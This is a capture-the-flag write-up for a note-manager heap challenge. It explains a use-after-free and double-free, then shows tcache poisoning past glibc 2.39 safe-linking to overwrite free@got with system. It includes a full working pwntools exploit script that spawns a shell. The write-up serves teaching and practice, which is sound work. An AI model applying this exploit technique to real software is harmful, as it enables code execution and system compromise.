---
title: note-manager
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  An eight-slot note manager. Deleting a note frees the chunk but leaves the slot marked as in use and the pointer live, which turns every operation into a use-after-free and makes double frees trivial.
summary: N0v4CTF 2026 · UAF, double free, tcache poison to free@got
solver: w6rst
files:
  - note_manager
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: $ORIGIN
  fortify: false
---

## 1. Initial Analysis

Menu: `1 Add note`, `2 Edit note`, `3 Show note`, `4 Delete note`,
`5 Exit`. Prompts are `Index: `, `Size: `, `Content: `.

Global slot table, stride `0x18`, eight entries:

<div class="code">
<pre><code>0x4040c0  ptr   (8 bytes)
0x4040c8  size  (8 bytes)
0x4040d0  used  (4 bytes, 1 after add)</code></pre>
</div>

Index validation rejects `< 0` and `> 7`. Add accepts `0x10 <= size <= 0x500`,
calls `malloc(size)`, stores ptr/size, sets `used = 1`, then
`read(0, ptr, size)`.

## 2. Program Analysis

<div class="code">
<pre><code>add     malloc(size); read(0, ptr, size)
edit    read(0, ptr, size)          // uses the stored size
show    write(1, ptr, size)
delete  free(ptr)                   // nothing else</code></pre>
</div>

Because `delete` never clears the slot, a freed chunk remains reachable:
`edit` and `show` still work on it, and `delete` can free it again. There is
no allocation size mismatch or overflow in `add` itself; the bug is entirely
in the lifetime management.

## 3. Vulnerability Analysis

`FUN_0040180b` (delete) is:

<div class="code">
<pre><code>call free([0x4040c0 + idx*0x18])
puts("Deleted.")</code></pre>
</div>

No `used = 0`, no `ptr = NULL`. Consequences:

* **Double free.** Selecting the same index twice calls `free` on the same
  chunk twice. The `used` guard still passes.
* **UAF read.** `show` after `delete` leaks the freed chunk's contents. For a
  tcache chunk that is the safe-linked `fd` and the `key`; for an unsorted-bin
  chunk it is a `main_arena` pointer.
* **UAF write.** `edit` after `delete` rewrites the freed chunk's `fd`, which
  is tcache poisoning, and can clear the tcache `key` to bypass the
  double-free check.
* **Stale size.** `edit`/`show` trust the stored size, so a freed large chunk
  reallocated as a small one can still be written with the old, larger size.

glibc 2.39 has safe-linking, so a tcache `fd` must be stored as
`ptr ^ (chunk_addr >> 12)`. The UAF read provides the value needed for that
key.

## 4. Exploitation Strategy

1. Allocate a `0x500` chunk (larger than tcache, so it goes to the unsorted
   bin) plus three `0x80` chunks to keep the heap layout stable.
2. Free the `0x500` chunk and `show` it. The unsorted-bin `fd`/`bk` is a
   `main_arena` pointer, so `libc.address = leak - 0x204b20` for this libc.
3. Free two `0x80` chunks and `show` the second. Its `fd` is the safe-linked
   encoding of a null next pointer, i.e. `chunk_addr >> 12`. Shifting left by
   12 recovers the heap page used as the safe-linking key.
4. `edit` the tcache head and rewrite its `fd` to `free@got`, encoded with
   `ptr ^ (heap_page >> 12)`.
5. Two allocs pop the tcache list: the first returns the original chunk (store
   `"/bin/sh"`), the second returns `free@got` (store `system`).
6. Delete the note holding `"/bin/sh"`. `free(ptr)` now resolves to `system`,
   so it executes `system("/bin/sh")`.

`free@got` is chosen instead of a hook because glibc 2.39 removed
`__free_hook`; Partial RELRO makes the GOT a valid target.

## 5. Exploit Development

Menu wrappers:

<div class="code">
<pre><code><span class="k">def</span> add(idx, size, data):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'1'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    sla(b<span class="s">'Size: '</span>, str(size).encode())
    sa(b<span class="s">'Content: '</span>, data)
<!-- -->
<span class="k">def</span> edit(idx, data):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'2'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    sa(b<span class="s">'Content: '</span>, data)
<!-- -->
<span class="k">def</span> show(idx, size=<span class="k">None</span>):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'3'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    io.recvuntil(b<span class="s">'Content: '</span>)
    <span class="k">return</span> io.recvn(size) <span class="k">if</span> size <span class="k">else</span> io.recvuntil(b<span class="s">'\n'</span>, drop=<span class="k">True</span>)
<!-- -->
<span class="k">def</span> delete(idx):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'4'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())</code></pre>
</div>

Content is sent with `sa` (no newline) because the program uses `read`, not
`fgets`; a trailing newline would become part of the note.

Heap and libc leaks, then poison:

<div class="code">
<pre><code>add(<span class="n">0</span>, <span class="n">0x500</span>, b<span class="s">'A'</span> * <span class="n">0x80</span>)
add(<span class="n">1</span>, <span class="n">0x80</span>, b<span class="s">'B'</span> * <span class="n">8</span>)
add(<span class="n">2</span>, <span class="n">0x80</span>, b<span class="s">'B'</span> * <span class="n">8</span>)
add(<span class="n">3</span>, <span class="n">0x80</span>, b<span class="s">'B'</span> * <span class="n">8</span>)
<!-- -->
delete(<span class="n">0</span>)
libc.address = u64(show(<span class="n">0</span>)[:<span class="n">8</span>].ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>)) - <span class="n">0x204b20</span>
<!-- -->
delete(<span class="n">2</span>)
delete(<span class="n">1</span>)
heap = u64(show(<span class="n">2</span>)[:<span class="n">8</span>].ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>)) &lt;&lt; <span class="n">12</span>
<!-- -->
edit(<span class="n">1</span>, p64((heap &gt;&gt; <span class="n">12</span>) ^ elf.got[<span class="s">'free'</span>]))
add(<span class="n">4</span>, <span class="n">0x80</span>, b<span class="s">'/bin/sh\x00'</span>)
add(<span class="n">5</span>, <span class="n">0x80</span>, p64(libc.sym[<span class="s">'system'</span>]))
delete(<span class="n">4</span>)</code></pre>
</div>

## 6. Final Exploit

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], sys.argv[<span class="n">2</span>], *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./note_manager_patched'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logbase(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<span class="k">def</span> mangle(heap_base, ptr):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ ptr
<span class="k">def</span> demangle(mangled_ptr, heap_base):<span class="k">return</span> (heap_base &gt;&gt; <span class="n">12</span>) ^ mangled_ptr
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># Lib-C library, can use pwninit/patchelf to patch binary</span>
libc = ELF(<span class="s">"./libc.so.6"</span>)
ld = ELF(<span class="s">"./ld-linux-x86-64.so.2"</span>)
<!-- -->
offset = <span class="n">72</span>
<!-- -->
io = start()
<!-- -->
<span class="k">def</span> add(idx, size, data):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'1'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    sla(b<span class="s">'Size: '</span>, str(size).encode())
    sa(b<span class="s">'Content: '</span>, data)
<!-- -->
<span class="k">def</span> edit(idx, data):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'2'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    sa(b<span class="s">'Content: '</span>, data)
<!-- -->
<span class="k">def</span> show(idx, size=<span class="k">None</span>):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'3'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
    io.recvuntil(b<span class="s">'Content: '</span>)
    <span class="k">if</span> size <span class="k">is</span> <span class="k">None</span>:
        <span class="k">return</span> io.recvuntil(b<span class="s">'\n'</span>, drop=<span class="k">True</span>)
    <span class="k">return</span> io.recvn(size)
<!-- -->
<span class="k">def</span> delete(idx):
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'4'</span>)
    sla(b<span class="s">'Index: '</span>, str(idx).encode())
<!-- -->
<span class="k">def</span> quit():
    sla(b<span class="s">'&gt; '</span>, b<span class="s">'5'</span>)
<!-- -->
add(<span class="n">0</span>, <span class="n">0x500</span>, b<span class="s">'A'</span>*<span class="n">0x80</span>)
add(<span class="n">1</span>,<span class="n">0x80</span>, b<span class="s">'B'</span>*<span class="n">0x8</span>)
add(<span class="n">2</span>,<span class="n">0x80</span>, b<span class="s">'B'</span>*<span class="n">0x8</span>)
add(<span class="n">3</span>,<span class="n">0x80</span>, b<span class="s">'B'</span>*<span class="n">0x8</span>)
delete(<span class="n">0</span>)
<!-- -->
leak = show(<span class="n">0</span>)[<span class="n">0</span>:<span class="n">8</span>]
leak = u64(leak.ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>))
libc.address = leak - <span class="n">0x204b20</span>
logleak(<span class="s">"leak"</span>, leak)
loglibc()
<!-- -->
delete(<span class="n">2</span>)
delete(<span class="n">1</span>)
heap_leak = show(<span class="n">2</span>)[<span class="n">0</span>:<span class="n">8</span>]
heap_leak = u64(heap_leak.ljust(<span class="n">8</span>, b<span class="s">'\x00'</span>)) &lt;&lt; <span class="n">12</span>
logleak(<span class="s">"heap_leak"</span>, heap_leak)
<!-- -->
system = libc.sym[<span class="s">'system'</span>]
binsh = next(libc.search(b<span class="s">'/bin/sh\x00'</span>))
got_puts = elf.got[<span class="s">'free'</span>]
edit(<span class="n">1</span>, p64(mangle(heap_leak,got_puts)))
<!-- -->
add(<span class="n">4</span>,<span class="n">0x80</span>, b<span class="s">'/bin/sh\x00'</span>)
add(<span class="n">5</span>,<span class="n">0x80</span>, p64(system))
delete(<span class="n">4</span>)
<!-- -->
<!-- -->
io.interactive()
<span class="c">#NVR{st1cky_n0tes_4r3_d4ng3r0us}</span></code></pre>
</div>

## 7. Conclusion

One missing assignment (`used = 0; ptr = NULL`) removes every lifetime
guarantee the manager relies on. The exploit is a standard tcache poisoning:
unsorted bin for libc, safe-linked null `fd` for the heap key, then redirect
the tcache list at `free@got`. The glibc 2.39 detail that decides the target
is the removal of `__free_hook`; the writable GOT is the replacement.

The practical pitfall is the safe-linking key. Without the heap leak, the
poisoned `fd` decodes to garbage and `malloc` crashes. The second UAF read is
not optional.

## Related

- [[Heap Exploitation Overview]]
- [[tcache and Safe-Linking]]
- [[Libc Identification and Offsets]]
- [[Pwn-Index]]
